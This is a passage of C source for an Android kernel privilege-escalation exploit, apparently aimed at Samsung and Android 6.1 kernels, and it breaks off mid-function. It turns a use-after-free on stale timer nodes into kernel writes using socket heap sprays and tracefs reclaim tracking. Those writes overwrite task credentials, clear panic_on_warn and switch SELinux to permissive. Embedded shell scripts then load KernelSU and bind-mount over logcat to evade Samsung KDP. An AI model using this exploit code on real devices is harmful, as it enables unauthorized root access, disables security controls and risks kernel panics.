static void release_vma_handler(int sig)
{
    (void)sig;
    if (g_frag_base)
    {
        munmap(g_frag_base, g_frag_len);
        g_frag_base = NULL;
        g_frag_len = 0;
    }
    if (atomic_load(&g_target_tgid) != 0 &&
        getpid() != (pid_t)atomic_load(&g_target_tgid))
        _exit(0);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    signal(SIGUSR1, release_vma_handler);
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    /*
     * The child must read the go byte, wait for the lockers, spin, execve,
     * and the exec'd image then runs main() as far as its argv[0] check,
     * which mallocs 48 MB first.  That is far more than the original 400 ms
     * budget, so poll for 20 s before giving up.
     */
    for (int i = 0; i < 100000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    /*
     * v16: the parked parent is the only thing that keeps the failed
     * plants' zombies unreaped.  If it dies, init reaps them and the
     * stale timer node is walked again, which can panic the kernel.  So
     * a Ctrl-C or a closed adb session must not take it down.
     */
    signal(SIGINT, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    logf("[!] fds=%d nofile=%llu\n", count_open_fds(), rlimit_nofile());
    logf("[!] leave this session alone; reboot the tablet to clean up\n");
    fflush(stdout);
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed slab page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
/*
 * Copy saved bytes back into a spray payload so that a second plant
 * that reuses the same page does not wipe them.  src_addr is the
 * absolute address the bytes belong to, base the address the payload
 * starts at.  Only the overlap between the payload and the blob is
 * rewritten; bytes outside the payload were never touched.
 */
static void copy_back(unsigned char *payload, unsigned long long base,
                      unsigned long long src_addr,
                      const unsigned char *src, size_t len)
{
    size_t off, skip, n;

    if (src_addr >= base)
    {
        off = (size_t)(src_addr - base);
        skip = 0;
    }
    else
    {
        off = 0;
        skip = (size_t)(base - src_addr);
    }
    if (off >= SOCKBUF || skip >= len)
        return;
    n = len - skip;
    if (off + n > SOCKBUF)
        n = SOCKBUF - off;
    if (n)
        memcpy(payload + off, src + skip, n);
}

static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/*
 * Samsung endgame, ported from SamTimer / BuSung-dev Root-My-Galaxy:
 *
 *   - the worker is already in u:r:init:s0 and has bind-mounted the bundled
 *     diabl0w/KernelSU ksud over /system/bin/logcat in a private mount
 *     namespace, so KDP does not SIGKILL a directly-exec'ed kdp-variant ksud;
 *   - the manager is pinned (me.weishu.kernelsu, samsung-v*), so there is no
 *     pm/find/unzip ladder and no --version probe (a direct exec gets
 *     KDP-killed and only adds noise);
 *   - the bundled ksud supports --kmi/--allow-shell; --allow-shell is
 *     required because the app's user service runs as the shell user and
 *     drives `su -c` for every post-load command;
 *   - SELinux is left to ksud's own restore.  Re-enforcing from userspace
 *     races ksud and can kill system_server on OneUI.
 */
static void write_ksu_script_samsung(void)
{
    static const char script_head[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] begin uid=$(id -u) enf=$(getenforce)\"\n"
        "echo \"[ksu] ctx=$(cat /proc/self/attr/current 2>/dev/null)\"\n"
        "PKG='";
    static const char script_tail[] =
        "KSUD=/data/local/tmp/w/ksud\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/local/tmp/ksud\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  echo '[ksu] ksud missing'; echo KSU_MISSING; exit 1\n"
        "fi\n"
        "echo \"[ksu] ksud=$KSUD size=$(stat -c %s \"$KSUD\" 2>/dev/null)\"\n"
        /* late-load registers the module asynchronously; probe with a
         * settle delay like the reference does. */
        "live() { sleep 1; grep -qi kernelsu /proc/modules 2>/dev/null "
        "&& echo yes || echo no; }\n"
        "LIVE=$(live)\n"
        "echo \"[ksu] live_initial=$LIVE\"\n"
        "if [ \"$LIVE\" = yes ]; then\n"
        "  echo '[ksu] already_live'; echo KSU_LOADED; exit 0\n"
        "fi\n"
        /* If the C-side bind mount worked, /system/bin/logcat IS ksud
         * (KDP-safe path).  Real logcat never prints ksud/KernelSU, and
         * the diabl0w build identifies itself as samsung-vX.Y. */
        "if /system/bin/logcat --version 2>/dev/null | "
        "grep -qiE 'ksud|kernelsu|samsung-v'; then\n"
        "  echo '[ksu] bind mount active, exec via logcat path'\n"
        "  /system/bin/logcat late-load --allow-shell --kmi \"$KMI\" "
        "--package-name \"$PKG\"\n"
        "  RC=$?\n"
        "else\n"
        "  echo '[ksu] no bind mount; direct exec (KDP may kill)'\n"
        "  \"$KSUD\" late-load --allow-shell --kmi \"$KMI\" "
        "--package-name \"$PKG\"\n"
        "  RC=$?\n"
        "fi\n"
        "echo \"[ksu] late-load rc=$RC\"\n"
        "i=0\n"
        "while [ $i -lt 50 ]; do\n"
        "  grep -q '^kernelsu ' /proc/modules && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if grep -q '^kernelsu ' /proc/modules; then\n"
        "  echo '[ksu] module live'; echo KSU_LOADED\n"
        "else\n"
        "  echo '[ksu] module NOT live'; echo KSU_MISSING\n"
        "fi\n"
        /* Evidence that must survive a panic: the module's klog (KDP/RKP
         * detection, hook installation) is only in dmesg. */
        "dmesg | tail -n 4000 > /data/local/tmp/w/dmesg_after_load.log "
        "2>&1\n"
        "echo \"[ksu] enf=$(getenforce)\"\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
        return;
    (void)!write(fd, script_head, sizeof(script_head) - 1);
    (void)!write(fd, g_cfg.samsung_package,
                 strlen(g_cfg.samsung_package));
    (void)!write(fd, "'\nKMI=", 6);
    (void)!write(fd, g_cfg.ksu_kmi, strlen(g_cfg.ksu_kmi));
    (void)!write(fd, "\n", 1);
    (void)!write(fd, script_tail, sizeof(script_tail) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

/* GhostLock's final stage, reduced to its root-child handoff. */
static void write_ksu_script(void)
{
    if (g_samsung_stage)
    {
        write_ksu_script_samsung();
        return;
    }

    static const char script_head[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] start uid=$(id -u) selinux=$(getenforce)\"\n"
        "grep -E '^(Cap|Seccomp)' /proc/self/status\n"
        /* Try upstream KernelSU, KernelSU-Next and SukiSU Ultra first. */
        "PKGS='me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra'\n";
    static const char script_tail[] =
        "KSUD=''\n"
        "PKG=''\n"
        "APK=''\n"
        "lib_for() {\n"
        "  d=$(dirname \"$1\")\n"
        "  for c in \"$d/lib/arm64/libksud.so\" "
        "\"$d/lib/arm64-v8a/libksud.so\"; do\n"
        "    if [ -x \"$c\" ]; then echo \"$c\"; return 0; fi\n"
        "  done\n"
        /* Repackagers may rename libksud.so.  ksud is a large executable
         * and is the only native lib containing the late-load marker. */
        "  [ -d \"$d/lib/arm64\" ] || return 1\n"
        "  for c in $(find \"$d/lib/arm64\" -name '*.so' -size +2M "
        "2>/dev/null); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    grep -aq 'late-load' \"$c\" 2>/dev/null || continue\n"
        "    grep -aq 'uapi' \"$c\" 2>/dev/null || continue\n"
        "    echo \"$c\"; return 0\n"
        "  done\n"
        "  return 1\n"
        "}\n"
        "for p in $PKGS; do\n"
        "  a=$(pm path \"$p\" 2>/dev/null | head -n1 | cut -d: -f2)\n"
        "  [ -n \"$a\" ] || continue\n"
        "  [ -n \"$APK\" ] || { APK=\"$a\"; PKG=\"$p\"; }\n"
        "  c=$(lib_for \"$a\") && { KSUD=\"$c\"; PKG=\"$p\"; APK=\"$a\"; "
        "break; }\n"
        "done\n"
        /* Repackaged managers (e.g. spoofed KernelSU-Next or SukiSU) can
         * use any package name, and pm is not always usable from this
         * context.  As uid 0 we can read /data/app directly, so scan for
         * libksud.so and derive the package from its install dir.  Prefer
         * a manager installed for user 0 over one in another user. */
        "if [ -z \"$KSUD\" ]; then\n"
        "  for c in $(find /data/app -name libksud.so 2>/dev/null | "
        "grep '/lib/arm64'); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    d=$(dirname \"$(dirname \"$(dirname \"$c\")\")\")\n"
        "    b=$(basename \"$d\"); p=${b%%-*}\n"
        "    if [ -z \"$KSUD\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"\n"
        "    fi\n"
        "    if [ -d \"/data/user/0/$p\" ] || "
        "[ -d \"/data/user_de/0/$p\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"; break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        /* Same scan, but for repackagers that renamed the ksud library. */
        "if [ -z \"$KSUD\" ]; then\n"
        "  for c in $(find /data/app -path '*/lib/arm64/*.so' "
        "-size +2M 2>/dev/null); do\n"
        "    [ -x \"$c\" ] || continue\n"
        "    grep -aq 'late-load' \"$c\" 2>/dev/null || continue\n"
        "    grep -aq 'uapi' \"$c\" 2>/dev/null || continue\n"
        "    d=$(dirname \"$(dirname \"$(dirname \"$c\")\")\")\n"
        "    b=$(basename \"$d\"); p=${b%%-*}\n"
        "    if [ -z \"$KSUD\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"\n"
        "    fi\n"
        "    if [ -d \"/data/user/0/$p\" ] || "
        "[ -d \"/data/user_de/0/$p\" ]; then\n"
        "      KSUD=\"$c\"; PKG=\"$p\"; APK=\"$d/base.apk\"; break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        /* pm fallback for environments where the direct scan is denied. */
        "if [ -z \"$KSUD\" ]; then\n"
        "  for line in $(pm list packages --user 0 -f 2>/dev/null); do\n"
        "    a=${line#package:}; a=${a%=*}\n"
        "    c=$(lib_for \"$a\") || continue\n"
        "    KSUD=\"$c\"; APK=\"$a\"; PKG=${line##*=}\n"
        "    break\n"
        "  done\n"
        "fi\n"
        /* Some installs keep native libs compressed inside the APK. */
        "if [ -z \"$KSUD\" ] && [ -n \"$APK\" ] && "
        "command -v unzip >/dev/null 2>&1; then\n"
        "  for e in lib/arm64-v8a/libksud.so lib/arm64/libksud.so; do\n"
        "    unzip -p \"$APK\" \"$e\" > /data/local/tmp/libksud.so 2>/dev/null\n"
        "    if [ -s /data/local/tmp/libksud.so ]; then\n"
        "      chmod 755 /data/local/tmp/libksud.so\n"
        "      KSUD=/data/local/tmp/libksud.so\n"
        "      break\n"
        "    fi\n"
        "  done\n"
        "fi\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  for c in /data/local/tmp/ksud /data/adb/ksu/bin/ksud; do\n"
        "    if [ -x \"$c\" ]; then KSUD=\"$c\"; break; fi\n"
        "  done\n"
        "fi\n"
        "if [ -z \"$PKG\" ]; then\n"
        "  for p in $PKGS; do\n"
        "    if pm list packages --user 0 2>/dev/null | "
        "grep -qx \"package:$p\"; then PKG=\"$p\"; break; fi\n"
        "  done\n"
        "fi\n"
        "[ -n \"$PKG\" ] || PKG=me.weishu.kernelsu\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
        "  echo \"[ksu] ksud missing (tried: $PKGS, any user-0 package "
        "with libksud.so, /data/local/tmp/ksud, /data/adb/ksu/bin/ksud)\"\n"
        "  echo KSU_MISSING\n"
        "  exit 1\n"
        "fi\n"
        "KSUVER=$(\"$KSUD\" --version 2>&1 | head -n1)\n"
        "echo \"[ksu] manager=$PKG ksud=$KSUD version=$KSUVER\"\n"
        "loaded() { grep -q '^kernelsu ' /proc/modules; }\n"
        "try_load() {\n"
        "  echo \"[ksu] late-load $*\"\n"
        "  \"$KSUD\" late-load \"$@\" 2>&1\n"
        "  echo \"[ksu] late-load rc=$?\"\n"
        "  loaded && return 0\n"
        "  sleep 0.5\n"
        "  return 1\n"
        "}\n"
        /* A module left over from an earlier run cannot be replaced by
         * init_module (it fails with EEXIST).  Loading is pointless then,
         * and a uapi mismatch is exactly what makes the manager report
         * "not installed", so detect it and tell the user to reboot. */
        "PRELOADED=0\n"
        "loaded && PRELOADED=1\n"
        /* Fork CLIs differ; try the flags each one is most likely to know. */
        "if [ \"$PRELOADED\" = 0 ]; then\n"
        "  try_load --kmi \"$KMI\" --allow-shell --package-name \"$PKG\" || \\\n"
        "  try_load --kmi \"$KMI\" --package-name \"$PKG\" || \\\n"
        "  try_load --allow-shell --package-name \"$PKG\" || \\\n"
        "  try_load --package-name \"$PKG\" || \\\n"
        "  try_load --kmi \"$KMI\" || \\\n"
        "  try_load\n"
        "fi\n"
        "i=0\n"
        "while [ $i -lt 100 ]; do\n"
        "  loaded && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if loaded; then\n"
        /* Compare the manager's own uapi with the loaded module's.  Newer
         * ksud builds expose it via "debug info"; older ones leave it
         * empty and we keep the old behaviour. */
        "  want=$(echo \"$KSUVER\" | "
        "sed -n 's/.*uapi: *\\([0-9][0-9]*\\).*/\\1/p')\n"
        "  got=$(\"$KSUD\" debug info 2>/dev/null | "
        "sed -n 's/^uapi_version: *\\([0-9][0-9]*\\).*/\\1/p')\n"
        "  echo \"[ksu] uapi manager=${want:-?} kernel=${got:-?} "
        "preloaded=$PRELOADED\"\n"
        "  if [ -n \"$want\" ] && [ -n \"$got\" ] && "
        "[ \"$want\" != \"$got\" ]; then\n"
        "    echo \"[ksu] loaded module is incompatible (uapi $got, "
        "manager needs $want); reboot, then run again\"\n"
        "    echo KSU_STALE\n"
        "  else\n"
        "    echo KSU_LOADED\n"
        "  fi\n"
        "else\n"
        "  echo KSU_MISSING\n"
        "fi\n"
        "echo 0 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "echo \"[ksu] enforce=$(getenforce)\"\n";
    int fd = open("/data/local/tmp/ksu_stage.sh",
                  O_WRONLY | O_CREAT | O_TRUNC, 0755);

    if (fd < 0)
        return;
    (void)!write(fd, script_head, sizeof(script_head) - 1);
    (void)!write(fd, "KMI=", 4);
    (void)!write(fd, g_cfg.ksu_kmi, strlen(g_cfg.ksu_kmi));
    (void)!write(fd, "\n", 1);
    (void)!write(fd, script_tail, sizeof(script_tail) - 1);
    close(fd);
    (void)chmod("/data/local/tmp/ksu_stage.sh", 0755);
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);
static void pool_reset(void);

/*
 * v16: keep a kernel warning from taking the device down.
 *
 * The public 6.1-android14-11 implementations note that the rb_erase
 * paths this exploit walks can raise a WARN, and that on their target
 * panic_on_warn happens to be 0 so the warning is harmless.  That is a
 * property of that build, not a guarantee: with panic_on_warn=1 the
 * same WARN panics the kernel, the framebuffer freezes and the tablet
 * has to be force rebooted - which is what happened on the previous run.
 *
 * The sysctl is readable from the shell domain, so the value is known
 * before anything is written.  Only when it is actually 1 do we spend a
 * plant on clearing it, and the write is checked by reading it back.
 *
 * The 8 byte store also clears the int right behind panic_on_warn, which
 * on this kernel is warn_limit (kallsyms: panic_on_warn+4) - the cap on
 * how many warnings are printed.  Losing it only means more log spam.
 */
/*
 * v17: put SELinux into permissive mode.
 *
 * The public 6.1-android14-11 ports do this first, before the cred
 * write, and it is the same offset they use: SELINUX_STATE + slide - 7.
 * The primitive stores 8 bytes, so that address ends exactly at
 * selinux_state + 0.  In this build's layout (BTF of the factory
 * boot.img) struct selinux_state is
 *     enforcing@0x0  checkreqprot@0x1  initialized@0x2  policycap@0x3
 * so the write clears `enforcing` and nothing else.  Writing at
 * selinux_state itself would also clear `initialized`, and a kernel
 * without a loaded policy refuses to fork apps - that is exactly the
 * mistake this offset avoids.  The seven bytes before the struct are
 * padding: the kallsyms has no symbol within 0x60 of selinux_state.
 */
static int make_selinux_permissive(unsigned char *raw)
{
    struct plant_res r;
    int enf = -1;
    FILE *f;

    f = fopen("/sys/fs/selinux/enforce", "r");
    if (f)
    {
        if (fscanf(f, "%d", &enf) != 1)
            enf = -2;
        fclose(f);
    }
    logf("[selinux] enforce before=%d\n", enf);
    if (enf == 0)
    {
        logf("[selinux] already permissive\n");
        return 0;
    }
    if (!g_slide)
    {
        logf("[-] no KASLR slide; cannot touch selinux_state\n");
        return -1;
    }
    memset(&r, 0, sizeof(r));
    for (int a = 0; a < 3 && !r.ok; a++)
    {
        pool_reset();
        logf("[+] permissive plant attempt %d/3 target=%#llx\n", a + 1,
             SELINUX_STATE_STATIC + g_slide - 7);
        run_plant(SELINUX_STATE_STATIC + g_slide - 7, 1, 0, &r, raw);
    }
    enf = -1;
    f = fopen("/sys/fs/selinux/enforce", "r");
    if (f)
    {
        if (fscanf(f, "%d", &enf) != 1)
            enf = -2;
        fclose(f);
    }
    logf("[selinux] enforce after=%d write_ok=%d\n", enf, r.ok);
    return enf == 0 ? 0 : -1;
}

static int ensure_panic_on_warn_zero(unsigned char *raw)
{
    int before = read_panic_on_warn();
    int after = before;

    if (before <= 0)
    {
        logf("[+] panic_on_warn is %d; nothing to do\n", before);
        return 0;
    }
    if (!g_slide)
    {
        logf("[-] no KASLR slide; cannot touch panic_on_warn\n");
        return -1;
    }
    for (int a = 0; a < 3 && after != 0; a++)
    {
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        pool_reset();
        logf("[+] panic_on_warn plant attempt %d/3 target=%#llx\n",
             a + 1, PANIC_ON_WARN_STATIC + g_slide);
        run_plant(PANIC_ON_WARN_STATIC + g_slide, 1, 0, &r, raw);
        if (!r.ok)
            continue;
        after = read_panic_on_warn();
    }
    logf("[+] panic_on_warn before=%d after=%d\n", before, after);
    return after == 0 ? 0 : -1;
}

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        /* Fresh pool per attempt: the previous attempt's payloads are dead
         * weight the moment its plant ended, and starting a burst inside
         * full queues starves the reclaim (see pool_reset). */
        pool_reset();
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
/*
 * Phase 1 pre-fills a small part of the pool before the target execs, which
 * catches a free that happens early.  It must stay small: it consumes the
 * same bounded queue capacity that the phase-2 burst needs at the free.
 */
#define SPRAY_PRE 256
/* Phase-2 send budget per spray thread, spent once the free is observed. */
#define SPRAY_POST 20000
/* How long phase 2 waits for the parent's page_free before giving up. */
#define SPRAY_WINDOW_MS 14000
static int g_opt_writes;
static _Atomic int g_burst, g_burst2, g_stop_spray;
/* Set by the parent the moment page_free for the victim slab appears in the
 * trace.  The spray holds its queue capacity until this is set and only then
 * spends it, so the budget is still unused when the page becomes available.
 */
static _Atomic int g_free_seen;
/* Spray accounting, logged once per plant: a burst that silently mostly
 * failed (EAGAIN/ENOBUFS) cannot reclaim anything no matter how long it runs. */
static _Atomic long g_send_ok, g_send_err;
/*
 * Two spray pools.  pool_a is the scratch pool until the fake-cred stage
 * lands; its queued skbuffs then hold the page the child's cred points
 * into, so it is pinned for the life of the process.  Every stage after
 * that runs on pool_b, which is released and refilled at each attempt so a
 * burst never starts inside a queue already filled by the previous plant.
 */
/*
 * v19: the spray pools, rewritten.
 *
 * v18 kept three counters - g_pool_a_n, g_pool_b_n and g_pool_n - but
 * only one of them was ever written.  pool_fill() counted the socket
 * pairs it created in g_pool_n and left the per pool counters at zero,
 * while pool_reset(), whose whole job is to release the queues of the
 * previous attempt, closed g_pool_a_n / g_pool_b_n sockets, that is,
 * none at all.  Every plant therefore leaked 2 * SPRAY_SOCKS = 4096
 * file descriptors, and the run hit RLIMIT_NOFILE at plant 4 of the
 * cred stage.
 *
 * One active pool, one spare and one pinned pool:
 *   g_pool     the pool the plant in flight sprays into
 *   g_spare    the pool pool_reset() switches to for the next plant
 *   g_pinned   the pool whose skbuffs hold a live cred's page; it is
 *              never closed and never reused
 *
 * The counter is the number of socket pairs that are really open, so a
 * partial fill can never be closed twice and a reset can never miss a
 * socket.
 */
static int g_pool_a[SPRAY_SOCKS][2];
static int g_pool_b[SPRAY_SOCKS][2];
static int (*g_pool)[2] = g_pool_a;  /* active pool for the plant in flight */
static int (*g_spare)[2] = g_pool_b; /* pool the next plant switches to */
static int g_pool_n;                 /* socket pairs open in g_pool */
static int (*g_pinned)[2];            /* pool that must never be closed */
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void pool_fill(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    if (g_pool == g_pinned)
        park_forever("spray pool aliases the pinned pool");
    /* Clear the whole slot first: a previous, larger fill must not
     * leave a stale descriptor behind that a later reset would close. */
    for (int i = 0; i < SPRAY_SOCKS; i++)
        g_pool[i][0] = g_pool[i][1] = -1;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
    {
        logf("[-] spray pool empty errno=%d fds=%d nofile=%llu\n", errno,
             count_open_fds(), rlimit_nofile());
        park_forever("no spray sockets");
    }
    logf("[i] spray pool filled pairs=%d fds=%d nofile=%llu\n", g_pool_n,
         count_open_fds(), rlimit_nofile());
}

/*
 * Release the spray pool the previous attempt filled and point g_pool at a
 * fresh one.  Closing both ends of every socketpair purges the queued
 * skbuffs and returns their pages to the buddy immediately, so the next
 * burst gets the full sndbuf instead of whatever the last plant left over.
 *
 * The one pool that must never be released is pool_a once g_fake_pinned is
 * set: its queues hold the fake cred page the child's task->cred points
 * into, and freeing a socket that still queues one of those skbuffs frees
 * the page under a live cred.  Before that, pool_a is scratch -- a
 * completed zero stage's rb node was erased from its tree when the child
 * was reaped and nothing else references payload content, so releasing is
 * safe on every path that reaches here (success, retryable exec, spill,
 * held-zombie miss: a missed plant is never reaped, so its stale nodes are
 * never dereferenced).
 */
static void pool_reset(void)
{
    int (*p)[2] = g_pool;
    int (*q)[2] = g_spare;

    /*
     * Release the pool the last plant filled.  Closing both ends of
     * every socket pair purges the queued skbuffs and hands their pages
     * back to the buddy, so the next burst starts with empty queues and
     * can reclaim the cred page again.
     *
     * The one pool that must never be released is the pinned one: its
     * queues hold the page a live cred points into, and freeing a
     * socket that still queues one of those skbuffs frees the page
     * under a live cred.
     */
    if (p != g_pinned)
    {
        for (int i = 0; i < g_pool_n; i++)
        {
            if (p[i][0] >= 0)
                close(p[i][0]);
            if (p[i][1] >= 0)
                close(p[i][1]);
            p[i][0] = p[i][1] = -1;
        }
    }
    g_pool_n = 0;
    /* The next plant sprays into the other pool.  The pinned pool is
     * never handed back to a fill. */
    if (q == g_pinned)
        q = p;
    g_pool = q;
    g_spare = p;
    logf("[i] spray pool released fds=%d nofile=%llu\n", count_open_fds(),
         rlimit_nofile());
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}


/*
 * One pass over a trace buffer in time order: report whether the victim pfn
 * was freed, and whether one of our spray threads allocated it *after* that
 * free.  Accepting a page_alloc that precedes the free as a hit is unsafe --
 * the page may still hold live timers, so reaping the zombie would run
 * rb_erase on kernel data and panic.  Ordering the two events inside one
 * scan makes "reclaimed" mean what run_plant needs it to mean.
 */
static void scan_reclaim(const unsigned char *b, size_t n,
                         unsigned long long pfn, int *free_seen, int *hit)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        unsigned type;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != (int)SLAB_ORDER)
            continue;
        type = u32(b, i - 8) & 0xffff;
        if (type == g_t_page_free)
        {
            *free_seen = 1;
            continue;
        }
        if (type != g_t_page_alloc || !*free_seen)
            continue;
        {
            int pid = (int)u32(b, i - 4);

            for (int j = 0; j < SPRAY_THREADS; j++)
                if (pid == atomic_load(&g_spray_tids[j]))
                {
                    *hit = 1;
                    return;
                }
        }
    }
}

/*
 * Drain every per-CPU raw ring continuously while a plant is racing.
 *
 * The previous code only read trace_pipe_raw after wait_zombie() and the PCP
 * slabinfo wait had finished.  On a busy device those waits can take seconds
 * (see the 3843ms pcp reclaim on the hardware log), while the exec'd image and
 * the spray keep filling the rings.  That loses the evidence in one of two
 * ways, both seen on the 6.1.172 hardware:
 *   - free_seen=0: the victim's mm_page_free is overwritten before it is read,
 *     so phase 2 waits its whole 14s window and bursts long after the page is
 *     gone;
 *   - free_seen=1, hit=0: the reclaim page_alloc is overwritten before the
 *     scanner knows about the free, so a successful reclaim is reported as a
 *     miss and the zombie is never reaped.
 *
 * Draining in the background from trace_start() until the plant ends keeps the
 * free -> reclaim pair together and lets phase 2 start at the first sign of
 * the free instead of a second too late.
 */
struct reclaim_watch
{
    unsigned char *raw;
    unsigned long long pfn;
    _Atomic int stop;
    /*
     * Set by the parent when the PCP slabinfo gate confirms the victim's
     * timers were freed.  On these kernels the page can leave through the PCP
     * lists without an mm_page_free that reaches tracefs, so the slab-count
     * drop is the authoritative free signal, not a secondary confirmation.
     */
    _Atomic int force_free;
    _Atomic int free_seen;
    _Atomic int hit;
    long free_ms;
    long start_ms;
};

static void *reclaim_watcher(void *x)
{
    struct reclaim_watch *w = x;
    int free = 0, hit = 0;

    while (!atomic_load(&w->stop) && !atomic_load(&g_stop_spray) && !hit)
    {
        if (atomic_load(&w->force_free) && !free)
        {
            free = 1;
            w->free_ms = now_ms() - w->start_ms;
            atomic_store(&w->free_seen, 1);
            atomic_store(&g_free_seen, 1);
        }
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], w->raw, 32u << 20);

            if (m <= 0)
                continue;
            scan_reclaim(w->raw, (size_t)m, w->pfn, &free, &hit);
            if (free && !atomic_load(&w->free_seen))
            {
                w->free_ms = now_ms() - w->start_ms;
                atomic_store(&w->free_seen, 1);
                atomic_store(&g_free_seen, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&w->hit, hit);
    return NULL;
}

static void stop_watch(struct reclaim_watch *w, pthread_t th)
{
    atomic_store(&w->stop, 1);
    pthread_join(th, NULL);
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    /* The abort paths set g_stop_spray without ever setting g_burst, so this
     * gate must honour it too; otherwise pthread_join never returns. */
    while (!atomic_load(&g_burst) && !atomic_load(&g_stop_spray))
        sched_yield();
    if (atomic_load(&g_stop_spray))
        return NULL;
    /*
     * MSG_DONTWAIT on every spray write.  The Samsung chain recycles its
     * pool per attempt (pool_reset), but the single-stage paths still
     * retry run_plant on one shared pool, and a full pool must never park
     * a thread inside write() forever -- pthread_join() then never
     * returns and the chain hangs.  A write that would block queues no
     * new skbuff anyway, so EAGAIN drops it without changing the reclaim
     * geometry: the same bytes still land, the same page allocations
     * still happen, they just cannot park a thread.
     */
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        if (send(g_pool[k][0], a->payload, SOCKBUF, MSG_DONTWAIT) > 0)
